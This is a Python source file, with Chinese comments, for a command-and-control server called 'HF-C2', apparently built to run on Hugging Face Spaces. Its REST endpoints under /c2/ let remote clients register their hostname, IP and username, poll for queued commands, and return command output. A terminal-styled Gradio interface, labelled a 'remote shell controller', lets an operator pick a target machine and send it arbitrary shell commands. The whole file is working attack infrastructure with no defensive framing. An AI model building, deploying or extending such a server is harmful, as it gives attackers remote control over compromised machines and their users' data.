import gradio as gr
import json
import os
import time
import uuid
from threading import Lock

from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse
from starlette.middleware.base import BaseHTTPMiddleware
from starlette.responses import Response

# ----------------------------------------------------------------------------
# 持久化状态
# ----------------------------------------------------------------------------
DATA_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "data.json")
lock = Lock()

state = {
    "clients": {},   # cid -> {hostname, ip, os, username, last_seen, status}
    "queue": {},     # cid -> [{command_id, command, sent_at}]
    "history": {},   # cid -> [{command_id, command, output, exit_code, ts}]
    "pending": {},   # command_id -> command  (用于回显命令原文)
    "log": [],       # 终端输出行
}


def load():
    global state
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as f:
                loaded = json.load(f)
            for k in ("clients", "queue", "history", "pending", "log"):
                if k in loaded:
                    state[k] = loaded[k]
        except Exception:
            pass


def save():
    try:
        with open(DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(state, f, ensure_ascii=False)
    except Exception:
        pass


def now():
    return time.strftime("%Y-%m-%d %H:%M:%S")


def safe_str(v, limit=None):
    if v is None:
        v = "?"
    if not isinstance(v, str):
        v = str(v)
    if limit:
        v = v[:limit]
    return v


def log_line(s):
    state["log"].append("[%s] %s" % (now(), s))
    if len(state["log"]) > 800:
        state["log"] = state["log"][-800:]
    save()


load()

# ----------------------------------------------------------------------------
# FastAPI 应用 + 自定义 REST 路由 (挂在 /c2/* 避免与 Gradio 自带 /api/* 冲突)
# ----------------------------------------------------------------------------
app = FastAPI()


@app.post("/c2/register")
async def api_register(request: Request):
    data = await request.json()
    cid = data.get("client_id") or str(uuid.uuid4())
    info = {
        "hostname": data.get("hostname", "?"),
        "ip": data.get("ip", "?"),
        "os": data.get("os", "?"),
        "username": data.get("username", "?"),
        "last_seen": now(),
        "status": "online",
    }
    with lock:
        state["clients"][cid] = info
        state["queue"].setdefault(cid, [])
        state["history"].setdefault(cid, [])
        log_line(">> REGISTER  %s  (%s)  ->  %s" % (info["hostname"], info["ip"], cid[:8]))
        save()
    return JSONResponse({"client_id": cid, "status": "ok"})


@app.get("/c2/poll")
async def api_poll(client_id: str):
    cid = client_id
    with lock:
        if cid not in state["clients"]:
            return JSONResponse({"command": None, "command_id": None, "error": "unknown client"})
        state["clients"][cid]["last_seen"] = now()
        state["clients"][cid]["status"] = "online"
        q = state["queue"].get(cid, [])
        if q:
            cmd = q.pop(0)
            state["queue"][cid] = q
            state["pending"][cmd["command_id"]] = cmd["command"]
            save()
            return JSONResponse({"command_id": cmd["command_id"], "command": cmd["command"]})
        save()
    return JSONResponse({"command": None, "command_id": None})


@app.post("/c2/result")
async def api_result(request: Request):
    data = await request.json()
    cid = data.get("client_id")
    cmd_id = data.get("command_id")
    with lock:
        cmd_text = state["pending"].pop(cmd_id, "(unknown)")
        rec = {
            "command_id": cmd_id,
            "command": cmd_text,
            "output": (data.get("output") or "")[:200000],
            "exit_code": data.get("exit_code"),
            "ts": now(),
        }
        state["history"].setdefault(cid, []).append(rec)
        log_line("<< RESULT  %s  (exit %s)\n%s" % (cid[:8], data.get("exit_code"), rec["output"][:3000]))
        save()
    return JSONResponse({"status": "ok"})


@app.post("/c2/heartbeat")
async def api_heartbeat(request: Request):
    data = await request.json()
    cid = data.get("client_id")
    with lock:
        if cid in state["clients"]:
            state["clients"][cid]["last_seen"] = now()
            state["clients"][cid]["status"] = "online"
            save()
    return JSONResponse({"status": "ok"})


# ----------------------------------------------------------------------------
# Gradio UI (仿 CMD 终端) + 把 CSS 注入到页面 <head>
# ----------------------------------------------------------------------------
CSS = """
:root { --term-bg:#0b0f0a; --term-fg:#33ff66; }
* { font-family: "Cascadia Code", "Consolas", "Lucida Console", monospace !important; }
body, .gradio-container { background:#000 !important; color:var(--term-fg) !important; }
.gradio-container { max-width:100% !important; }
.gr-button {
    background:#111 !important; color:var(--term-fg) !important;
    border:1px solid #2a6b3a !important; border-radius:0 !important;
    box-shadow:none !important; font-weight:bold; text-transform:uppercase; letter-spacing:1px;
}
.gr-button:hover { background:#163 !important; }
.gr-textbox textarea, .gr-textbox input {
    background:var(--term-bg) !important; color:var(--term-fg) !important;
    border:1px solid #2a6b3a !important; border-radius:0 !important;
    caret-color:var(--term-fg); font-size:14px; line-height:1.35;
}
.gr-dropdown select {
    background:var(--term-bg) !important; color:var(--term-fg) !important;
    border:1px solid #2a6b3a !important; border-radius:0 !important;
}
.gr-box, .gr-panel { background:#000 !important; border:1px solid #2a6b3a !important; border-radius:0 !important; }
.gr-form { border:0 !important; }
.term-title { color:var(--term-fg) !important; font-weight:bold; letter-spacing:2px; }
footer, .built-with { display:none !important; }
"""
CSS_HTML = "<style>" + CSS + "</style>"


class InjectCSS(BaseHTTPMiddleware):
    async def dispatch(self, request, call_next):
        resp = await call_next(request)
        if "text/html" in resp.headers.get("content-type", ""):
            body = b""
            async for chunk in resp.body_iterator:
                body += chunk
            body = body.replace(b"</head>", CSS_HTML.encode() + b"</head>", 1)
            headers = {
                k: v for k, v in resp.headers.items()
                if k.lower() not in ("content-length", "content-encoding")
            }
            return Response(
                content=body,
                status_code=resp.status_code,
                headers=headers,
                media_type=resp.media_type,
            )
        return resp


app.add_middleware(InjectCSS)

with gr.Blocks(title="HF-C2 // TERMINAL") as demo:
    gr.Markdown('<div class="term-title">C:\\HF-C2&gt; _  —  remote shell controller</div>')

    with gr.Row():
        client_box = gr.Dropdown(label="target", choices=[], interactive=True, scale=4)
        refresh_btn = gr.Button("refresh", scale=1)
        clear_btn = gr.Button("clear", scale=1)

    with gr.Row():
        cmd_box = gr.Textbox(label="command", placeholder="type command and press Enter ...", scale=5)
        send_btn = gr.Button("execute", scale=1)

    term_box = gr.Textbox(
        label="",
        value="",
        lines=28,
        interactive=False,
        show_label=False,
    )

    status_box = gr.Textbox(label="clients", value="(none)", lines=6, interactive=False)

    # ------------------------------------------------------------------ 逻辑
    def refresh_terminal():
        with lock:
            return "\n".join(state["log"])

    def refresh_clients():
        with lock:
            choices = []
            lines = []
            for cid, c in list(state["clients"].items()):
                if not isinstance(c, dict):
                    state["clients"].pop(cid, None)
                    continue
                choices.append(cid)
                lines.append(
                    "%-14s %-15s %-10s %-12s %s"
                    % (
                        safe_str(c.get("hostname"), 14),
                        safe_str(c.get("ip"), 15),
                        cid[:8],
                        safe_str(c.get("status"), 12),
                        safe_str(c.get("last_seen")),
                    )
                )
            status = "\n".join(lines) if lines else "(no clients connected)"
            save()
        return gr.Dropdown(choices=choices), gr.Textbox(value=status)

    def refresh_all():
        term = refresh_terminal()
        clients, status = refresh_clients()
        return gr.Textbox(value=term), clients, gr.Textbox(value=status)

    def send_command(cid, cmd):
        if not cid:
            log_line("!! no target selected")
            return refresh_all()
        if not cmd or not cmd.strip():
            log_line("!! empty command")
            return refresh_all()
        cmd_id = str(uuid.uuid4())
        with lock:
            state["queue"].setdefault(cid, []).append(
                {"command_id": cmd_id, "command": cmd, "sent_at": now()}
            )
            log_line(">> SEND  -> %s : %s" % (cid[:8], cmd))
            save()
        return refresh_all()

    def clear_log():
        with lock:
            state["log"] = []
            save()
        return gr.Textbox(value="")

    timer = gr.Timer(3.0)
    timer.tick(fn=refresh_all, inputs=None, outputs=[term_box, client_box, status_box])

    refresh_btn.click(fn=refresh_all, inputs=None, outputs=[term_box, client_box, status_box])
    clear_btn.click(fn=clear_log, inputs=None, outputs=[term_box])
    send_btn.click(fn=send_command, inputs=[client_box, cmd_box], outputs=[term_box, client_box, status_box])
    cmd_box.submit(fn=send_command, inputs=[client_box, cmd_box], outputs=[term_box, client_box, status_box])

    demo.load(fn=refresh_all, inputs=None, outputs=[term_box, client_box, status_box])

# 把 Gradio 挂载到我们自己的 FastAPI 应用上 (UI 在 /, 自定义 API 在 /c2/*)
app = gr.mount_gradio_app(app, demo, path="/")

if __name__ == "__main__":
    import uvicorn

    uvicorn.run(app, host="0.0.0.0", port=int(os.environ.get("PORT", 7860)))
